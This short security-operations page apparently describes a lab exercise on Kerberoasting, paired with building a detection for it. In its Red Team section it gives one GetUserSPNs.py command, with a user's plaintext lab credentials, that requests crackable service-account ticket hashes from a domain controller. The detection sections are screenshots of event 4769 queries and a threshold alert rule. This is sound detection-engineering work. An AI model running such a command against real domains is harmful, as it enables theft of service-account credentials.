---
title: "Kerberoasting"
date: 2026-12-13
weight: 2
aliases:
  - /security-operations/kerberoasting-investigation/
  - /detection-engineering/kerberoasting-detection/
---

Kerberoasting is the use of a valid set of user credentials in order to request a TGS for service accounts so that you can decrypt the service account password. It is not common for a workstation / user to query service accounts in such a volume unless it is administrative in nature.

Based on this assumption, we will create the red and blue team sections as mentioned above.

## Red Team

```
Sudo getuserspns.py potam.local/khoi:P@ssword1!? -dc-ip 192.168.2.129 -request
```

![GetUserSPNs output with TGS hashes for svc_sql and svc_sql2](images/getuserspns-output.webp)

## Blue Team

![4769 service ticket requests with RC4-HMAC encryption](images/kibana-4769-rc4.webp)

## Detection

### Detection Build

![threshold rule on 4769 grouped by source.ip](images/threshold-rule.webp)

![schedule rule](images/schedule-rule.webp)

![Potential Kerberoasting activity alert fired](images/alert-fired.webp)
